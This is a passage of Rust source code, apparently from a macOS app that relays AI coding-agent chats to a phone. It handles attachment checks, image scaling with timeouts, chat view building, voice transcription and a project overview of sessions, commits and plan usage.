            let ext = img.ext.as_deref().filter(|e| *e == "pdf" || coool_remote::live::TEXT_EXTS.contains(e)).unwrap_or("txt");
            if coool_remote::live::file_type(&img.bytes, false).is_none() {
                return Err("not a file coool can send".into());
            }
            let dir = coool_core::attach::store_dir().ok_or("no attachment store")?;
            let a = coool_core::attach::store_bytes(&dir, &format!("iPhone file.{ext}"), &img.bytes).map_err(|e| format!("{e:#}"))?;
            if a.kind != coool_core::attach::AttachKind::File {
                return Err("not a file coool can send".into());
            }
            return serde_json::to_value(a).map_err(|e| e.to_string());
        }
        // Checked again by its bytes; stored as a pasted image is (named by its hash in coool's own store).
        if !coool_core::attach::is_image(&img.bytes[..img.bytes.len().min(4096)]) || img.bytes.len() as u64 > coool_core::attach::MAX_IMAGE_BYTES {
            return Err("not an image coool can send".into());
        }
        let dir = coool_core::attach::store_dir().ok_or("no attachment store")?;
        let ext = match img.mime {
            "image/png" => "png",
            "image/gif" => "gif",
            "image/webp" => "webp",
            _ => "jpg",
        };
        let a = coool_core::attach::store_bytes(&dir, &format!("iPhone image.{ext}"), &img.bytes).map_err(|e| format!("{e:#}"))?;
        if a.kind != coool_core::attach::AttachKind::Image {
            return Err("not an image coool can send".into());
        }
        serde_json::to_value(a).map_err(|e| e.to_string())
    }

    fn ready(&self) -> bool {
        let Ok(core) = self.core() else { return false };
        // The chats a host kept running are here, and the pump has passed on all they did before.
        crate::chathost::all_in(&core) && view(|v| v.loaded) && core.chats.lock().unwrap().values().all(|c| c.seq >= c.quiet_until || c.exit_sent || !c.handle.is_running())
    }

    fn at_mac(&self) -> bool {
        let Ok(core) = self.core() else { return false };
        core.notifier.focused() && crate::menubar::stats::presence().idle_secs.is_some_and(|s| s < 60.0)
    }

    fn changed(&self) {
        let _ = self.app.emit("remote-changed", ());
    }
}

/// From the refresher, once it has read every session.
pub(crate) fn on_loaded() {
    view(|v| v.loaded = true);
}

/// Attachments the engine hands back: only ones `store_image` made (an image or, minor 2, a file in coool's store).
fn attachments(atts: &[Value]) -> Result<Vec<coool_core::attach::Attachment>, String> {
    atts.iter()
        .map(|v| {
            let a: coool_core::attach::Attachment = serde_json::from_value(v.clone()).map_err(|_| "a bad attachment".to_string())?;
            let dir = coool_core::attach::store_dir().ok_or("no attachment store")?;
            let ok = match a.kind {
                coool_core::attach::AttachKind::Image => a.key.as_deref().is_some_and(|k| coool_core::attach::stored(&dir, k).is_some_and(|(p, _)| a.path.as_deref() == Some(&*p.to_string_lossy()))),
                coool_core::attach::AttachKind::File => a.path.as_deref().is_some_and(|p| {
                    let p = std::path::Path::new(p);
                    let files = dir.join("files");
                    p.is_file() && p.canonicalize().ok().zip(files.canonicalize().ok()).is_some_and(|(p, f)| p.starts_with(f))
                }),
            };
            if ok { Ok(a) } else { Err("an attachment that isn't in coool's store".to_string()) }
        })
        .collect()
}

/// How long the decoders (`sips`, AVFoundation) get for one picture: they read files an agent made, and some files are
/// made to take for ever.
const DECODE: std::time::Duration = std::time::Duration::from_secs(10);

/// Runs a decoder, a process of its own, and kills it when `until` comes. True: it finished well.
fn run_until(cmd: &mut std::process::Command, until: std::time::Instant) -> bool {
    run_into(cmd, std::process::Stdio::null(), until)
}

/// The same, with what it prints going to `out`.
fn run_into(cmd: &mut std::process::Command, out: std::process::Stdio, until: std::time::Instant) -> bool {
    use std::process::Stdio;
    let Ok(mut c) = cmd.stdin(Stdio::null()).stdout(out).stderr(Stdio::null()).spawn() else { return false };
    loop {
        match c.try_wait() {
            Ok(Some(s)) => return s.success(),
            Ok(None) if std::time::Instant::now() < until => std::thread::sleep(std::time::Duration::from_millis(10)),
            _ => {
                let _ = c.kill();
                let _ = c.wait();
                return false;
            }
        }
    }
}

/// Where decoders work, set at launch: in Remote's own folder, not the temporary one, which an agent's sandbox may let
/// it write to.
static WORK: std::sync::OnceLock<std::path::PathBuf> = std::sync::OnceLock::new();

/// A folder for one picture or recording, only this user's and under a name nobody can know before; gone when dropped.
struct Private(std::path::PathBuf);

impl Private {
    fn new() -> Option<Private> {
        use std::os::unix::fs::DirBuilderExt;
        let base = WORK.get().cloned().unwrap_or_else(std::env::temp_dir);
        let dir = base.join(format!("work-{}", crate::device::mcp::random_token()));
        let mut b = std::fs::DirBuilder::new();
        b.mode(0o700);
        if b.create(&dir).is_err() {
            std::fs::create_dir_all(&base).ok()?;
            b.create(&dir).ok()?;
        }
        Some(Private(dir))
    }
    fn join(&self, name: &str) -> std::path::PathBuf {
        self.0.join(name)
    }
}

impl Drop for Private {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

/// Work folders a coool that crashed left behind (another one that runs now is done with its own within an hour).
fn clean_work(base: &std::path::Path) {
    for e in std::fs::read_dir(base).into_iter().flatten().flatten() {
        let old = e.metadata().and_then(|m| m.modified()).ok().and_then(|t| t.elapsed().ok()).is_some_and(|a| a.as_secs() > 3_600);
        if old && e.file_name().to_string_lossy().starts_with("work-") {
            let _ = std::fs::remove_dir_all(e.path());
        }
    }
}

/// The picture a decoder wrote: a plain file, a JPEG, and no more read than `max` (None: it is larger).
fn read_jpeg(p: &std::path::Path, max: usize) -> Result<Option<Vec<u8>>, String> {
    use std::io::Read;
    use std::os::unix::fs::OpenOptionsExt;
    const BAD: &str = "couldn't scale the image";
    let f = std::fs::OpenOptions::new().read(true).custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK).open(p).map_err(|_| BAD)?;
    if !f.metadata().is_ok_and(|m| m.is_file()) {
        return Err(BAD.into());
    }
    let mut b = Vec::new();
    f.take(max as u64 + 1).read_to_end(&mut b).map_err(|_| BAD)?;
    if !b.starts_with(&[0xff, 0xd8, 0xff]) {
        return Err(BAD.into());
    }
    Ok((b.len() <= max).then_some(b))
}

/// An image's longer side in pixels, as `sips` reads it (None: it can't).
fn longer_side(src: &std::path::Path, work: &Private, until: std::time::Instant) -> Option<u32> {
    let said = work.join("size.txt");
    let ok = run_into(std::process::Command::new("/usr/bin/sips").args(["-g", "pixelWidth", "-g", "pixelHeight"]).arg(src), std::fs::File::create(&said).ok()?.into(), until);
    // The first line is the file's own path.
    let text = std::fs::read(&said).ok().filter(|_| ok)?;
    String::from_utf8_lossy(&text).lines().skip(1).filter_map(|l| l.trim().strip_prefix("pixel")?.split_once(": ")?.1.parse().ok()).max()
}

/// An image scaled for the phone (`sips`, built into macOS): JPEG, at most `edge` px, at most `max` bytes. A smaller one
/// keeps its size (`sips -Z` would scale it up).
fn phone_jpeg(src: &std::path::Path, edge: u32, max: usize, until: std::time::Instant) -> Result<Vec<u8>, String> {
    let work = Private::new().ok_or("couldn't scale the image")?;
    let dst = work.join("out.jpg");
    let mut out = Err("couldn't scale the image".to_string());
    let edge = longer_side(src, &work, until).map_or(edge, |s| s.clamp(1, edge));
    for (e, q) in [(edge, 70), (edge * 3 / 4, 60), (edge / 2, 55)] {
        let mut sips = std::process::Command::new("/usr/bin/sips");
        sips.args(["-Z", &e.max(1).to_string(), "-s", "format", "jpeg", "-s", "formatOptions", &q.to_string()]).arg(src).arg("--out").arg(&dst);
        if !run_until(&mut sips, until) {
            break;
        }
        match read_jpeg(&dst, max) {
            Ok(Some(b)) => {
                out = Ok(b);
                break;
            }
            Ok(None) => out = Err("the image is too large for the phone".into()),
            Err(e) => {
                out = Err(e);
                break;
            }
        }
    }
    out
}

/// Device frames: taken off the engine's thread (a capture can take a moment), the newest kept per (chat, panel).
#[derive(Default)]
struct Frame {
    jpeg: Option<Vec<u8>>,
    busy: bool,
    error: Option<String>,
}

static FRAMES: Mutex<Option<HashMap<(usize, String), Frame>>> = Mutex::new(None);

/// The latest picture of a chat's panel (view only), and a new capture started for next time.
fn frame_for(app: &AppHandle, chat: usize, device: &str) -> Result<Option<Vec<u8>>, String> {
    let key = (chat, device.to_string());
    let (out, start) = {
        let mut g = FRAMES.lock().unwrap();
        let f = g.get_or_insert_with(HashMap::new).entry(key.clone()).or_default();
        if let Some(e) = f.error.take() {
            return Err(e);
        }
        let start = !f.busy;
        f.busy = true;
        (f.jpeg.take(), start)
    };
    if start {
        let app = app.clone();
        let device = device.to_string();
        let _ = std::thread::Builder::new().name("coool-remote-frame".into()).spawn(move || {
            let devices = app.state::<Arc<crate::device::Devices>>();
            let r: Result<Option<Vec<u8>>, String> = match device.as_str() {
                "browser" => crate::device::web::remote_frame(&devices, chat, 420.0),
                "simulator" => match devices.bound(chat) {
                    Some(udid) => devices.helper(&udid).and_then(|h| h.call(json!({ "cmd": "snapshot", "maxDim": 420.0, "quality": 0.45 }), std::time::Duration::from_secs(5))).and_then(|r| {
                        use base64::Engine;
                        let b = r["jpeg"].as_str().ok_or("no picture")?;
                        base64::engine::general_purpose::STANDARD.decode(b).map(Some).map_err(|e| e.to_string())
                    }),
                    None => Err("this chat has no simulator".into()),
                },
                _ => Err("the sandbox Mac's picture isn't available on the phone yet".into()),
            };
            let mut g = FRAMES.lock().unwrap();
            let f = g.get_or_insert_with(HashMap::new).entry((chat, device)).or_default();
            f.busy = false;
            match r {
                Ok(j) => f.jpeg = j.or(f.jpeg.take()),
                Err(e) => f.error = Some(e),
            }
        });
    }
    Ok(out)
}

/// A chat's live view from its events (only what the chat itself holds): the items changed after `since`, and
/// what happens now. `pictures`: the phone takes the agent's (minor 3); `made`: whether coool made such a record.
fn build_view(events: &[ChatEvent], cwd: &str, since: Option<u64>, pictures: bool, made: &dyn Fn(&ToolPictures) -> bool) -> ChatView {
    let mut items: Vec<(u64, Value)> = Vec::new();
    let mut at: HashMap<String, usize> = HashMap::new();
    let mut stream = String::new();
    let mut thinking = false;
    let mut state = "idle";
    let mut turn_start: Option<u64> = None;
    let (mut steps, mut edits) = (0u32, 0u32);
    let mut running: Vec<(String, String)> = Vec::new();
    // Sub-agents: tool id -> (label, steps, current step, done).
    let mut agents: Vec<(String, String, u32, Option<String>, bool)> = Vec::new();
    let clip = |t: &str, n: usize| -> String { if t.chars().count() > n { t.chars().take(n).collect() } else { t.to_string() } };
    fn put(items: &mut Vec<(u64, Value)>, at: &mut HashMap<String, usize>, k: String, seq: u64, v: Value) {
        if let Some(i) = at.get(&k) {
            items[*i] = (seq, v);
        } else {
            at.insert(k, items.len());
            items.push((seq, v));
        }
    }
    for e in events {
        match &e.kind {
            ChatEventKind::UserMessage { id, text, steer, attachments, .. } => {
                // coool's own message to the agent: a notice, not something the person wrote.
                if let Some(t) = tags::by_coool(text) {
                    put(&mut items, &mut at, format!("n:{}", e.seq), e.seq, json!({"k": format!("n:{}", e.seq), "role": "notice", "text": clip(t, 600), "ts": e.ts}));
                    if !*steer {
                        turn_start = Some(e.ts);
                        steps = 0;
                        edits = 0;
                        agents.clear();
                    }
                    continue;
                }
                let images: Vec<Value> = attachments.iter().filter(|a| a.kind == coool_core::attach::AttachKind::Image).filter_map(|a| a.key.as_ref().map(|k| json!({"key": k, "name": a.name}))).collect();
                let mut v = json!({"k": format!("u:{id}"), "role": "user", "text": clip(tags::message(text), 4000), "ts": e.ts});
                if *steer {
                    v["steer"] = json!(true);
                }
                if !images.is_empty() {
                    v["images"] = json!(images);
                }
                put(&mut items, &mut at, format!("u:{id}"), e.seq, v);
                if !*steer {
                    turn_start = Some(e.ts);
                    steps = 0;
                    edits = 0;
                    agents.clear();
                }
            }
            ChatEventKind::TextDelta { text, parent_tool_id: None, .. } => {
                stream.push_str(text);
                thinking = false;
            }
            ChatEventKind::ThinkingDelta { parent_tool_id: None, .. } => thinking = true,
            ChatEventKind::AssistantMessage { id, text, parent_tool_id: None, .. } => {
                stream.clear();
                thinking = false;
                if !text.is_empty() {
                    put(&mut items, &mut at, format!("a:{id}"), e.seq, json!({"k": format!("a:{id}"), "role": "assistant", "text": clip(text, 6000), "ts": e.ts}));
                }
            }
            ChatEventKind::ToolStart { id, name, summary, input, parent_tool_id } => {
                if let Some(p) = parent_tool_id {
                    if let Some(a) = agents.iter_mut().find(|a| &a.0 == p) {
                        a.2 += 1;
                        a.3 = Some(clip(&format!("{name} · {summary}"), 120));
                    }
                    continue;
                }
                steps += 1;
                stream.clear();
                let is_agent = matches!(name.as_str(), "Task" | "Agent");
                let mut v = json!({"k": format!("t:{id}"), "role": if is_agent { "agent" } else { "tool" }, "tool": name, "text": clip(summary, 300), "ts": e.ts});
                if let Some(d) = diff_of(name, input, cwd) {
                    edits += 1;
                    v["diff"] = json!(d);
                }
                if is_agent {
                    let label = input.get("description").and_then(Value::as_str).unwrap_or(summary);
                    agents.push((id.clone(), clip(label, 80), 0, None, false));
                }
                running.push((id.clone(), clip(&format!("{name} · {summary}"), 160)));
                put(&mut items, &mut at, format!("t:{id}"), e.seq, v);
            }
            ChatEventKind::ToolEnd { id, ok, .. } => {
                running.retain(|(r, _)| r != id);
                if let Some(a) = agents.iter_mut().find(|a| &a.0 == id) {
                    a.4 = true;
                    a.3 = None;
                }
                if let Some(i) = at.get(&format!("t:{id}")).copied() {
                    let mut v = items[i].1.clone();
                    v["ok"] = json!(ok);
                    if let Some(a) = agents.iter().find(|a| &a.0 == id) {
                        v["steps"] = json!(a.2);
                    }
                    items[i] = (e.seq, v);
                }
            }
            ChatEventKind::Notice { text, .. } => put(&mut items, &mut at, format!("n:{}", e.seq), e.seq, json!({"k": format!("n:{}", e.seq), "role": "notice", "text": clip(text, 600), "ts": e.ts})),
            ChatEventKind::State { state: st } => {
                state = match st {
                    ChatState::Idle => "idle",
                    ChatState::Working => "working",
                    ChatState::WaitingPermission => "waiting",
                };
            }
            ChatEventKind::TurnEnd { .. } => {
                stream.clear();
                thinking = false;
                running.clear();
                turn_start = None;
            }
            ChatEventKind::Exited { .. } => state = "ended",
            ChatEventKind::Restarted => state = "idle",
            _ => {}
        }
    }
    // Minor 2: the notes the Mac's strip shows (queued, and unused after the turn), newest last.
    let mut notes: Vec<(String, String, &'static str, usize)> = Vec::new();
    for e in events {
        if let ChatEventKind::Steer { note_id, text, state, attachments, .. } = &e.kind {
            let st = match state {
                coool_core::chat::SteerState::Queued => "queued",
                coool_core::chat::SteerState::Unused => "unused",
                coool_core::chat::SteerState::PickedUp => "picked_up",
                coool_core::chat::SteerState::Interrupted => "interrupted",
                coool_core::chat::SteerState::Cancelled => "cancelled",
            };
            notes.retain(|n| &n.0 != note_id);
            notes.push((note_id.clone(), clip(tags::message(text), 600), st, attachments.len()));
        }
    }
    notes.retain(|n| n.2 == "queued" || n.2 == "unused");
    let skip = notes.len().saturating_sub(12);
    let notes: Vec<Value> = notes.into_iter().skip(skip).map(|(id, text, st, n)| json!({"id": id, "text": text, "state": st, "atts": n})).collect();
    let cursor = events.last().map(|e| e.seq).unwrap_or(0);
    let tail: String = {
        let n = stream.chars().count();
        stream.chars().skip(n.saturating_sub(3000)).collect()
    };
    let live = json!({
        "state": state,
        "text": if tail.is_empty() { Value::Null } else { json!(tail) },
        "thinking": thinking && state == "working",
        "step": running.last().map(|(_, s)| s.clone()),
        "agents": agents.iter().map(|a| json!({"id": a.0, "label": a.1, "steps": a.2, "step": a.3, "done": a.4})).collect::<Vec<_>>(),
        "tally": {"steps": steps, "edits": edits, "since": turn_start},
        "notes": notes,
    });
    // Minor 3: the agent's pictures. An item is sent again at the event that gave it some.
    let shown = if pictures { shots::pictures(events, made) } else { HashMap::new() };
    for (id, s) in &shown {
        if let Some(&i) = at.get(&format!("t:{id}")) {
            items[i].0 = items[i].0.max(s.seq);
        }
    }
    let mut out: Vec<Value> = items.into_iter().filter(|(q, _)| since.is_none_or(|c| *q > c)).map(|(_, v)| v).collect();
    if since.is_none() {
        // The whole view: the newest 80 items.
        let skip = out.len().saturating_sub(80);
        out.drain(..skip);
    }
    for v in &mut out {
        let Some(s) = v["k"].as_str().and_then(|k| k.strip_prefix("t:")).and_then(|id| shown.get(id)) else { continue };
        let pics = shots::images(s);
        if let Some(c) = &s.caption {
            v["caption"] = json!(c);
        }
        if !pics.is_empty() {
            v["images"] = json!(pics);
            if s.own {
                v["shot"] = json!(true);
            }
        }
    }
    ChatView { items: out, cursor, live, meta: Value::Null }
}

/// A chat's queued notes: (id, text, attachments), from its events.
fn queued_notes(events: &[ChatEvent]) -> Vec<(String, String, Vec<coool_core::attach::Attachment>)> {
    let mut out: Vec<(String, String, Vec<coool_core::attach::Attachment>, bool)> = Vec::new();
    for e in events {
        if let ChatEventKind::Steer { note_id, text, state, attachments, .. } = &e.kind {
            out.retain(|n| &n.0 != note_id);
            out.push((note_id.clone(), text.clone(), attachments.clone(), *state == coool_core::chat::SteerState::Queued));
        }
    }
    out.into_iter().filter(|n| n.3).map(|(a, b, c, _)| (a, b, c)).collect()
}

/// The models a chat can switch to, as the Mac's model menu lists them: the CLI's own list for that chat, else Settings
/// > General's list for its CLI.
fn chat_models_of(core: &Core, chat: usize) -> Vec<(String, String)> {
    let Some(handle) = core.chats.lock().unwrap().get(&chat).map(|c| c.handle.clone()) else { return vec![] };
    let (events, _) = handle.events_since(0);
    let own = events.iter().rev().find_map(|e| match &e.kind {
        ChatEventKind::Ready { models, .. } if !models.is_empty() => Some(models.iter().map(|m| (m.id.clone(), m.label.clone())).collect::<Vec<_>>()),
        _ => None,
    });
    if let Some(o) = own {
        return o;
    }
    let provider = core.hub.lock().unwrap().chats().into_iter().find(|c| c.id == chat).map(|c| c.provider);
    let cli = if provider == Some(coool_core::model::Provider::Codex) { Cli::Codex } else { Cli::Claude };
    view(|v| v.models.get(&cli).cloned().unwrap_or_default())
}

/// Minor 2: what the Mac's composer shows for a chat: its model and the models it can switch to, its mode (read only
/// on the phone), context used and the window, and the CLI's slash commands (those coool answers itself marked
/// `app`, terminal-only ones `terminal`).
fn meta_of(core: &Core, chat: usize, events: &[ChatEvent]) -> Value {
    let Some(info) = core.hub.lock().unwrap().chats().into_iter().find(|c| c.id == chat) else { return Value::Null };
    let codex = info.provider == coool_core::model::Provider::Codex;
    let (mut context, mut window) = (0u64, None);
    let mut slash: Vec<Value> = Vec::new();
    let mut rich: Option<Vec<Value>> = None;
    for e in events {
        match &e.kind {
            ChatEventKind::Ready { slash_commands, context_window, .. } => {
                slash = slash_commands.iter().map(|c| json!({"name": c.name, "description": c.description.chars().take(160).collect::<String>(), "kind": "command"})).collect();
                window = context_window.or(window);
            }
            ChatEventKind::Commands { commands } => {
                rich = Some(commands.iter().map(|c| json!({"name": c.name, "description": c.description.chars().take(160).collect::<String>(), "hint": c.argument_hint, "kind": match c.kind { coool_core::chat::CommandKind::Command => "command", coool_core::chat::CommandKind::Skill => "skill", coool_core::chat::CommandKind::Terminal => "terminal" }})).collect());
            }
            ChatEventKind::Usage { tokens, context_window, .. } => {
                if tokens.context > 0 {
                    context = tokens.context;
                }
                window = context_window.or(window);
            }
            _ => {}
        }
    }
    let mut commands = rich.unwrap_or(slash);
    // The ones the Mac's composer handles itself (ChatComposer's NATIVE): the phone opens its own equivalents.
    for (name, what) in [("model", "Switch the model"), ("context", "Context used"), ("usage", "Plan usage"), ("status", "This chat's status"), ("clear", "Start over in a new chat")] {
        commands.retain(|c| c["name"] != name);
        commands.push(json!({"name": name, "description": what, "kind": "app"}));
    }
    commands.sort_by(|a, b| a["name"].as_str().cmp(&b["name"].as_str()));
    commands.truncate(200);
    let mode_label = match info.permission_mode.as_str() {
        "default" => "Ask",
        "acceptEdits" => "Accept edits",
        "plan" => "Plan",
        "bypassPermissions" => "Bypass",
        "untrusted" => "Untrusted",
        "on-request" => "On request",
        "never" => "Never ask",
        m => m,
    };
    let models: Vec<Value> = chat_models_of(core, chat).into_iter().map(|(id, label)| json!({"id": id, "label": if label.is_empty() { id.clone() } else { label }})).collect();
    json!({
        "cli": if codex { "codex" } else { "claude" },
        "model": info.model,
        "models": models,
        "model_locked": if models.is_empty() { json!("This chat hasn't listed its models yet") } else { Value::Null },
        "mode": info.permission_mode,
        "mode_label": mode_label,
        "context": context,
        "window": window,
        "commands": commands,
    })
}

// ---------------------------------------------------------------- voice from the phone (minor 2)

/// Messages for the engine to send (a transcription's result), taken every tick.
static OUTBOX: Mutex<Vec<(String, String, Value)>> = Mutex::new(Vec::new());
/// Recordings waiting for the page's voice settings and then the dictation: by job id, the device, the command's id
/// and the samples (16 kHz mono). In memory only, and gone when the job ends.
static VOICE: Mutex<Option<HashMap<String, (String, String, Vec<f32>, u64)>>> = Mutex::new(None);

fn voice_reply(device: &str, of: &str, r: Result<(String, String), String>) {
    let b = match r {
        Ok((text, heard)) => json!({"of": of, "t": "transcribe", "ok": true, "text": text, "heard": heard}),
        Err(e) => json!({"of": of, "t": "transcribe", "ok": false, "error": e}),
    };
    OUTBOX.lock().unwrap().push((device.to_string(), "result".into(), b));
}

/// Decodes a recording from the phone to 16 kHz mono with macOS's own `afconvert` (AAC can't be read otherwise),
/// in a private temporary folder that is deleted at once.
fn decode_audio(audio: &[u8], mime: &str) -> Result<Vec<f32>, String> {
    if mime == "audio/wav" {
        return coool_whisper::audio::parse_wav(audio);
    }
    let dir = Private::new().ok_or("couldn't make a private folder")?;
    let (inp, out) = (dir.join("in.m4a"), dir.join("out.wav"));
    std::fs::write(&inp, audio).map_err(|e| e.to_string())?;
    let st = std::process::Command::new("/usr/bin/afconvert").arg("-f").arg("WAVE").arg("-d").arg("LEI16@16000").arg("-c").arg("1").arg(&inp).arg(&out).stdout(std::process::Stdio::null()).stderr(std::process::Stdio::null()).status().map_err(|e| e.to_string())?;
    if !st.success() {
        return Err("that recording can't be read".to_string());
    }
    coool_whisper::audio::read_wav(&out)
}

/// A recording from the phone: decoded and checked here, then the page is asked to run it through coool's own
/// dictation with the person's voice settings (`remote_voice_run`), and to clean it and apply their word memory
/// (`remote_voice_done`), as a dictation on the Mac is. The answer goes back as the command's result.
fn voice_job(app: &AppHandle, job: coool_remote::Transcribe) -> Result<(), String> {
    let samples = decode_audio(&job.audio, job.mime)?;
    let secs = samples.len() as f32 / 16_000.0;
    if secs > coool_remote::live::MAX_AUDIO_SECS {
        return Err(format!("that recording is {secs:.0} s long; two minutes at most"));
    }
    let id = coool_remote::proto::random_id();
    VOICE.lock().unwrap().get_or_insert_with(HashMap::new).insert(id.clone(), (job.device.clone(), job.of.clone(), samples, now_ms()));
    app.emit("remote-voice", json!({"id": id})).map_err(|e| e.to_string())?;
    // No answer from the page within two minutes: say so, and forget the recording.
    let (device, of) = (job.device, job.of);
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(120));
        if VOICE.lock().unwrap().as_mut().and_then(|m| m.remove(&id)).is_some() {
            voice_reply(&device, &of, Err("coool on the Mac didn't transcribe it (is its window open?)".into()));
        }
    });
    Ok(())
}

/// The page runs a phone's recording through the dictation engine with the person's settings (model, translate or
/// transcribe, language, their words). Returns the raw transcript, which the page cleans before `remote_voice_done`.
#[tauri::command(async)]
pub fn remote_voice_run(app: AppHandle, v: State<'_, Arc<crate::voice::Voice>>, id: String, req: crate::voice::StopReq) -> Res<crate::voice::engine::Transcript> {
    let samples = VOICE.lock().unwrap().as_mut().and_then(|m| m.get_mut(&id).map(|x| std::mem::take(&mut x.2))).ok_or("no such recording")?;
    let r = crate::voice::transcribe_samples(&app, &v, samples, &req);
    if let Err(e) = &r
        && let Some((device, of, _, _)) = VOICE.lock().unwrap().as_mut().and_then(|m| m.remove(&id))
    {
        voice_reply(&device, &of, Err(e.clone()));
    }
    r
}

/// The page's cleaned, corrected text for a phone's recording (or why there is none): sent back to the phone.
#[tauri::command(async)]
pub fn remote_voice_done(remote: State<'_, RemoteState>, id: String, text: Option<String>, heard: Option<String>, error: Option<String>) -> Res<()> {
    let Some((device, of, _, _)) = VOICE.lock().unwrap().as_mut().and_then(|m| m.remove(&id)) else { return Ok(()) };
    let r = match error {
        Some(e) => Err(e),
        None => Ok((text.unwrap_or_default().chars().take(coool_remote::rules::MAX_TEXT).collect(), heard.unwrap_or_else(|| "words".into()))),
    };
    voice_reply(&device, &of, r);
    remote.0.nudge();
    Ok(())
}

/// Mission control for the phone: per project, the live sessions with their sub-agents, the changes ledger, the
/// files two sessions edit, the commit trail; and plan usage (the usage ring's numbers).
fn overview_of(core: &Core) -> Value {
    let now = now_ms();
    let home = dirs::home_dir().map(|h| h.to_string_lossy().into_owned()).unwrap_or_default();
    let (sessions, timelines) = view(|v| (v.sessions.clone(), v.timelines.clone()));
    let mut by: Vec<(String, Vec<(SessionInfo, String)>)> = Vec::new();
    for (s, _, root) in &sessions {
        if root.is_empty() {
            continue;
        }
        match by.iter_mut().find(|(r, _)| r == root) {
            Some((_, v)) => v.push((s.clone(), root.clone())),
            None => by.push((root.clone(), vec![(s.clone(), root.clone())])),
        }
    }
    let mut projects = Vec::new();
    for (root, ss) in by.iter().take(12) {
        let live: Vec<&SessionInfo> = ss.iter().map(|(s, _)| s).filter(|s| s.state != "ended").collect();
        let recent = ss.iter().any(|(s, _)| now.saturating_sub(s.last_activity) < 6 * 3_600_000);
        if live.is_empty() && !recent {
            continue;
        }
        let mut changes: Vec<overview::Change> = Vec::new();
        let mut agents = Vec::new();
        for (s, _) in ss {
            let Some(t) = timelines.get(&s.id) else { continue };
            let steps: Vec<Step> = t
                .activity
                .iter()
                .map(|a| Step {
                    ts: hms_ms(&a.ts, now).unwrap_or(now),
                    kind: match a.kind {
                        ActivityKind::Prompt => StepKind::Prompt,
                        ActivityKind::Tool => StepKind::Tool,
                        ActivityKind::Error => StepKind::Error(a.step),
                        _ => StepKind::Other,
                    },
                    text: &a.text,
                })
                .collect();
            changes.extend(overview::changes(&s.id, &steps, &t.root, &home).into_iter().filter(|c| now.saturating_sub(c.ts) < 6 * 3_600_000));
            if s.state == "working" {
                let running: Vec<Value> = t.agents.iter().filter(|a| !a.2).map(|a| json!({"label": a.0.chars().take(80).collect::<String>(), "step": a.1})).collect();
                if !running.is_empty() {
                    agents.push(json!({"session": s.id, "agents": running}));
                }
            }
        }
        let overlaps: Vec<Value> = overview::overlaps(&changes, 3_600_000)
            .into_iter()
            .take(5)
            .map(|o| {
                let names: Vec<String> = o.sessions.iter().map(|id| ss.iter().find(|(s, _)| &s.id == id).map(|(s, _)| s.title.clone()).unwrap_or_default()).collect();
                json!({"file": o.file, "sessions": o.sessions, "titles": names, "ts": o.ts})
            })
            .collect();
        changes.sort_by(|a, b| b.ts.cmp(&a.ts));
        changes.truncate(14);
        let (commits, branch) = trail_of(root, now);
        projects.push(json!({
            "name": base(root),
            "working": live.iter().filter(|s| s.state == "working").count(),
            "needs": live.iter().filter(|s| s.state == "waiting").count(),
            "idle": live.iter().filter(|s| s.state == "idle").count(),
            "sessions": live.iter().map(|s| &s.id).collect::<Vec<_>>(),
            "agents": agents,
            "changes": changes,
            "overlaps": overlaps,
            "commits": commits,
            "branch": branch,
        }));
    }
    let usage = |p: coool_core::model::Provider| {
        core.usage.get(p).map(|u| {
            json!({
                "plan": u.plan,
                "stale": u.stale,
                "windows": u.windows.iter().filter(|w| w.used_percent.is_some()).take(4).map(|w| json!({"label": w.label, "kind": w.kind, "percent": w.used_percent, "resets": w.resets_ms})).collect::<Vec<_>>(),
            })
        })
    };
    // A self-test shows no plan usage of the person's.
    let usage = if core.selftest.is_some() {
        json!({"claude": {"plan": "Invented", "windows": [{"label": "Current session", "kind": "session", "percent": 42.0, "resets": now + 7_200_000}, {"label": "Weekly", "kind": "weekly", "percent": 18.0, "resets": now + 3 * 86_400_000}]}})
    } else {
        // The helper-only plans beside them, as Settings > Usage shows them (the cached CLI status: no probe here).
        let st = core.ladder.status(false);
        let windows = |ws: Option<&Vec<coool_core::usage::UsageWindow>>| -> Vec<coool_remote::overview::UsageWindow> {
            ws.map(|ws| ws.iter().map(|w| coool_remote::overview::UsageWindow { label: w.label.clone(), kind: w.kind.clone(), percent: w.used_percent, resets: w.resets_ms }).collect()).unwrap_or_default()
        };
        let opencode = coool_remote::overview::extra_usage(st.opencode.installed, st.opencode.logged_in, Some(st.opencode.plan.as_deref().unwrap_or("OpenCode Go")), &windows(st.opencode_usage.as_ref()), now);
        let antigravity = coool_remote::overview::extra_usage(st.antigravity.installed, st.antigravity.logged_in, st.antigravity.plan.as_deref(), &windows(st.antigravity_usage.as_ref()), now);
        json!({"claude": usage(coool_core::model::Provider::Claude), "codex": usage(coool_core::model::Provider::Codex), "opencode": opencode, "antigravity": antigravity})
    };
    json!({"projects": projects, "usage": usage})
}

/// A project's latest commits (subject, when, how many files), read at most once a minute.
fn trail_of(root: &str, now: u64) -> (Vec<Value>, Option<String>) {
    if let Some((at, rows, branch)) = view(|v| v.trails.get(root).cloned())
        && now.saturating_sub(at) < 60_000
    {
        return (rows, branch);
    }
    let (rows, branch) = match coool_core::gitlog::trail(std::path::Path::new(root)) {
        Ok(t) => (
            t.commits.iter().take(6).map(|c| json!({"short": c.short, "subject": c.subject.chars().take(100).collect::<String>(), "ts": c.time_ms, "files": c.files.len() as u32 + c.files_more, "merge": c.merge.is_some()})).collect(),
            t.branch,
        ),
        Err(_) => (vec![], None),
    };
    view(|v| v.trails.insert(root.to_string(), (now, rows.clone(), branch.clone())));
    (rows, branch)
}

/// Settings > Remote's handle on the engine.
pub struct RemoteState(pub Arc<Remote>);

pub fn init(app: &AppHandle, core: &Arc<Core>) {
    let (dir, keys): (std::path::PathBuf, Box<dyn coool_remote::keystore::KeyStore>) = match &core.selftest {
        // A self-test never touches the Keychain: a test-only file store in its own folder.
        Some(t) => (t.dir().join(".coool-remote"), Box::new(coool_remote::keystore::FileStore(t.dir().join(".coool-remote-identity")))),
        None => (dirs::config_dir().map(|d| d.join("coool").join("remote")).unwrap_or_else(std::env::temp_dir), Box::new(coool_remote::keystore::Keychain)),
    };
    let work = WORK.get_or_init(|| dir.join("work"));
    clean_work(work);
    let relay = std::env::var("COOOL_REMOTE_RELAY").ok().filter(|_| core.selftest.is_some()).unwrap_or_else(|| DEFAULT_RELAY.to_string());
